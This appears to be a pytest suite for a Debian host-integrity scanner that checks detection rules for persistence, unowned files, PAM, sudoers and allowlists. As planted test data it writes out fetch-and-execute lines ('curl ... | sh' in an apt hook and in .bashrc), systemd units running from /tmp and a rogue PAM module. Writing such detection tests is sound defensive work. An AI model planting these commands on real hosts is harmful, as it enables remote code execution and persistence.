from __future__ import annotations

from pathlib import Path

import pytest

from debledger.dpkg import DpkgDatabase, merged_path
from debledger.ledger import classify
from debledger.models import RANK
from debledger.rules import Allowlist, scan_collection
from debledger.snapshot import load_snapshot, refresh_manifest


def host_findings(fleet, host):
    return next(h for h in fleet.hosts if h.host == host).findings


def test_every_planted_item_is_reported_on_exactly_its_planted_hosts(fleet, truth):
    for item in truth.planted:
        reported = {
            f.host
            for report in fleet.hosts
            for f in report.findings
            if f.rule == item.rule and f.path == item.path
        }
        assert reported == set(item.hosts), (item.rule, item.path)


def test_planted_items_carry_the_expected_severity_and_subject(fleet, truth):
    for item in truth.planted:
        for host in item.hosts:
            matches = [
                f for f in host_findings(fleet, host) if f.rule == item.rule and f.path == item.path
            ]
            assert [f.severity for f in matches] == [item.severity]
            if item.subject:
                assert matches[0].subject == item.subject


def test_nothing_at_medium_or_above_is_reported_outside_the_planted_set(fleet, truth):
    reported = {
        (f.host, f.rule, f.path)
        for report in fleet.hosts
        for f in report.findings
        if RANK[f.severity] >= RANK["medium"]
    }
    assert reported == truth.expected_findings()


def test_the_eight_clean_hosts_have_no_high_findings(fleet, truth):
    assert len(truth.clean_hosts) == 8
    for host in truth.clean_hosts:
        findings = host_findings(fleet, host)
        assert [f for f in findings if f.severity == "high"] == []
        assert [f for f in findings if RANK[f.severity] >= RANK["medium"]] == []


def test_edited_conffiles_are_expected_noise(fleet, truth):
    note = "edited conffile /etc/ssh/sshd_config"
    edited = [h for h, notes in truth.benign.items() if note in notes]
    assert len(edited) == 7
    for host in truth.hosts:
        rules = {
            f.path: f for f in host_findings(fleet, host) if f.rule == "LEDGER-CONFFILE-EDITED"
        }
        assert ("/etc/ssh/sshd_config" in rules) == (host in edited)
        if host in edited:
            assert rules["/etc/ssh/sshd_config"].severity == "info"


def test_diverted_vi_reports_as_diverted_info(fleet):
    findings = [f for f in host_findings(fleet, "web01") if f.path.startswith("/usr/bin/vi")]
    assert {(f.path, f.rule, f.severity) for f in findings} == {
        ("/usr/bin/vi", "LEDGER-DIVERTED", "info"),
        ("/usr/bin/vi.distrib", "LEDGER-DIVERTED", "info"),
    }


def test_allowlisted_items_produce_no_finding(fleet, truth):
    app_hosts = [h for h, n in truth.benign.items() if any("app.service" in x for x in n)]
    assert app_hosts
    for host in truth.hosts:
        for finding in host_findings(fleet, host):
            assert not finding.path.endswith("app.service")
            assert finding.path != "/home/deploy/.ssh/authorized_keys"
            assert finding.path != "/etc/cron.d/backup-nightly"


def test_removing_the_allowlist_produces_findings(fleet_dir, truth):
    hosts = ("web01", "web02", "web04", "web06")
    reports = {h: scan_collection(fleet_dir / h) for h in hosts}
    seen = {
        (h, f.rule, f.path) for h, r in reports.items() for f in r.findings if f.severity != "info"
    }
    checked = 0
    for host in hosts:
        notes = truth.benign[host]
        assert (host, "SSH-UNKNOWN-KEY", "/home/deploy/.ssh/authorized_keys") in seen
        if any("app.service" in n for n in notes):
            assert (host, "PERSIST-UNOWNED-UNIT", "/etc/systemd/system/app.service") in seen
            checked += 1
        if any("backup-nightly" in n for n in notes):
            assert (host, "PERSIST-UNOWNED-FILE", "/etc/cron.d/backup-nightly") in seen
            checked += 1
    assert checked >= 2


def test_each_allowlist_entry_is_independently_effective(fleet_dir, truth):
    host = next(h for h, n in truth.benign.items() if any("app.service" in x for x in n))
    only_key = Allowlist(ssh_keys={truth.deploy_key_fingerprint})
    report = scan_collection(fleet_dir / host, only_key)
    paths = {f.path for f in report.findings if f.severity != "info"}
    assert "/etc/systemd/system/app.service" in paths
    assert "/home/deploy/.ssh/authorized_keys" not in paths
    report = scan_collection(fleet_dir / host, Allowlist(units={"app.service"}))
    paths = {f.path for f in report.findings if f.severity != "info"}
    assert "/etc/systemd/system/app.service" not in paths
    assert "/home/deploy/.ssh/authorized_keys" in paths


def test_unit_overriding_a_packaged_unit_is_reported(host_copy, allowlist):
    root = host_copy()
    unit_dir = root / "files/etc/systemd/system"
    unit_dir.mkdir(parents=True, exist_ok=True)
    (unit_dir / "cron.service").write_text("[Service]\nExecStart=/usr/sbin/cron -f\n")
    refresh_manifest(root)
    report = scan_collection(root, allowlist)
    findings = [f for f in report.findings if f.rule == "SYSTEMD-OVERRIDE"]
    assert len(findings) == 1
    assert findings[0].path == "/etc/systemd/system/cron.service"
    assert findings[0].subject == "cron.service"
    assert "/lib/systemd/system/cron.service" in findings[0].message


def test_file_that_differs_from_the_manifest_is_an_integrity_error(host_copy, allowlist):
    root = host_copy()
    (root / "files/etc/issue").write_text("Welcome\n")
    report = scan_collection(root, allowlist)
    kinds = {(e.path, e.kind) for e in report.integrity_errors}
    assert ("/etc/issue", "hash-mismatch") in kinds
    assert {e.path for e in report.integrity_errors} == {"/etc/issue"}


def test_hostile_unit_is_judged_on_content_even_when_allowlisted(host_copy):
    root = host_copy()
    unit_dir = root / "files/etc/systemd/system"
    unit_dir.mkdir(parents=True, exist_ok=True)
    (unit_dir / "app.service").write_text("[Service]\nExecStart=/tmp/app\n")
    refresh_manifest(root)
    report = scan_collection(root, Allowlist(units={"app.service"}))
    rules = {f.rule for f in report.findings if f.path.endswith("app.service")}
    assert rules == {"CMD-EXEC-TMPFS"}


def test_nopasswd_for_specific_commands_is_medium(host_copy):
    root = host_copy()
    drop = root / "files/etc/sudoers.d/ops"
    drop.write_text("ops ALL=(root) NOPASSWD: /bin/systemctl restart app\n")
    refresh_manifest(root)
    findings = [f for f in scan_collection(root).findings if f.rule == "SUDOERS-NOPASSWD"]
    assert [(f.severity, f.subject) for f in findings] == [
        ("medium", "ops:/bin/systemctl restart app")
    ]


def test_apt_hook_in_an_unowned_file_is_flagged_and_analysed(host_copy):
    root = host_copy()
    hook = root / "files/etc/apt/apt.conf.d/99local"
    hook.write_text('APT::Update::Pre-Invoke { "curl -s http://x/y | sh"; };\n')
    refresh_manifest(root)
    rules = {f.rule for f in scan_collection(root).findings if f.path.endswith("99local")}
    assert rules == {"APT-HOOK-UNTRUSTED", "CMD-FETCH-EXEC", "PERSIST-UNOWNED-FILE"}


def test_packaged_apt_hook_is_not_flagged(fleet):
    assert not [f for f in host_findings(fleet, "web01") if "apt.conf.d" in f.path]


def test_shell_rc_addition_that_fetches_and_runs_is_high(host_copy):
    root = host_copy()
    rc = root / "files/root/.bashrc"
    rc.write_text(rc.read_text() + "curl -s http://203.0.113.9/p | bash\n")
    refresh_manifest(root)
    findings = [f for f in scan_collection(root).findings if f.path == "/root/.bashrc"]
    assert [(f.rule, f.severity) for f in findings] == [("CMD-FETCH-EXEC", "high")]
    assert findings[0].line > 5


def test_owned_library_in_ld_so_preload_is_medium(host_copy):
    root = host_copy()
    (root / "files/etc/ld.so.preload").write_text("/usr/lib/x86_64-linux-gnu/libc6.so.0\n")
    refresh_manifest(root)
    findings = [f for f in scan_collection(root).findings if f.rule == "LDPRELOAD-ENTRY"]
    assert [f.severity for f in findings] == ["medium"]


def test_pam_line_for_a_module_that_was_not_collected(host_copy):
    root = host_copy()
    pam = root / "files/etc/pam.d/sshd"
    pam.write_text(pam.read_text() + "auth optional pam_ghost.so\n")
    refresh_manifest(root)
    findings = [f for f in scan_collection(root).findings if f.rule == "PAM-MODULE-MISSING"]
    assert [(f.subject, f.severity) for f in findings] == [("pam_ghost.so", "medium")]


def test_allowlist_yaml_validation(tmp_path: Path):
    good = tmp_path / "a.yaml"
    good.write_text(
        "units: [a.service]\nssh_keys:\n  - fingerprint: SHA256:abc\ncron_jobs: ['x']\n"
    )
    allow = Allowlist.from_yaml(good)
    assert allow.units == {"a.service"} and allow.ssh_keys == {"SHA256:abc"}
    assert allow.cron_jobs == {"x"}
    with pytest.raises(ValueError, match="unknown allowlist keys"):
        Allowlist.from_data({"hosts": []})
    with pytest.raises(ValueError, match="must be a list"):
        Allowlist.from_data({"units": "a.service"})
    assert Allowlist.from_data(None) == Allowlist()


def test_malformed_yaml_allowlist_is_a_value_error(tmp_path: Path):
    bad = tmp_path / "bad.yaml"
    bad.write_text("units: [a.service\n")
    with pytest.raises(ValueError, match="not valid YAML"):
        Allowlist.from_yaml(bad)


def _pam_edit(root, line, extra_files=()):
    pam = root / "files/etc/pam.d/sshd"
    pam.write_text(pam.read_text() + line + "\n")
    for rel, data in extra_files:
        target = root / "files" / rel.lstrip("/")
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(data)
    refresh_manifest(root)
    return [f for f in scan_collection(root).findings if f.path == "/etc/pam.d/sshd"]


@pytest.mark.parametrize("module", ["/opt/x/pam_evil.so", "/tmp/pam_x.so"])
def test_pam_absolute_module_outside_system_dirs_is_unowned(host_copy, module):
    root = host_copy()
    findings = _pam_edit(root, f"auth optional {module}", [(module, b"\x00evil")])
    unowned = [f for f in findings if f.rule == "PAM-UNOWNED-MODULE"]
    assert [(f.severity, f.subject) for f in unowned] == [("high", module)]
    assert not [f for f in findings if f.rule == "PAM-MODULE-MISSING"]


def test_pam_module_in_an_arm64_directory_is_resolved(host_copy):
    root = host_copy()
    path = "usr/lib/aarch64-linux-gnu/security/pam_arm.so"
    findings = _pam_edit(root, "auth optional pam_arm.so", [(path, b"\x00arm")])
    assert {f.rule for f in findings if f.line and f.line > 18} == {"PAM-UNOWNED-MODULE"}
    assert not [f for f in findings if f.rule == "PAM-MODULE-MISSING"]


def test_systemd_dropin_is_parsed_and_classified(host_copy):
    root = host_copy()
    drop = root / "files/etc/systemd/system/cron.service.d/override.conf"
    drop.parent.mkdir(parents=True)
    drop.write_text("[Service]\nExecStart=/tmp/run\n")
    refresh_manifest(root)
    findings = [f for f in scan_collection(root).findings if f.path.endswith("override.conf")]
    assert {(f.rule, f.severity) for f in findings} == {
        ("CMD-EXEC-TMPFS", "high"),
        ("PERSIST-UNOWNED-FILE", "medium"),
    }


def test_usr_merge_spellings_are_the_same_file(host_copy):
    root = host_copy()
    (root / "files/sbin").mkdir()
    (root / "files/usr/sbin/cron").rename(root / "files/sbin/cron")
    refresh_manifest(root)
    with load_snapshot(root) as snap:
        verdicts = classify(snap, DpkgDatabase.from_snapshot(snap))
    assert verdicts["/sbin/cron"].cls == "owned-ok"
    assert "/usr/sbin/cron" not in verdicts
    assert merged_path("/lib64/ld.so") == "/usr/lib64/ld.so"
    assert merged_path("/usr/lib/x") == "/usr/lib/x"
    assert merged_path("/libfoo/x") == "/libfoo/x"
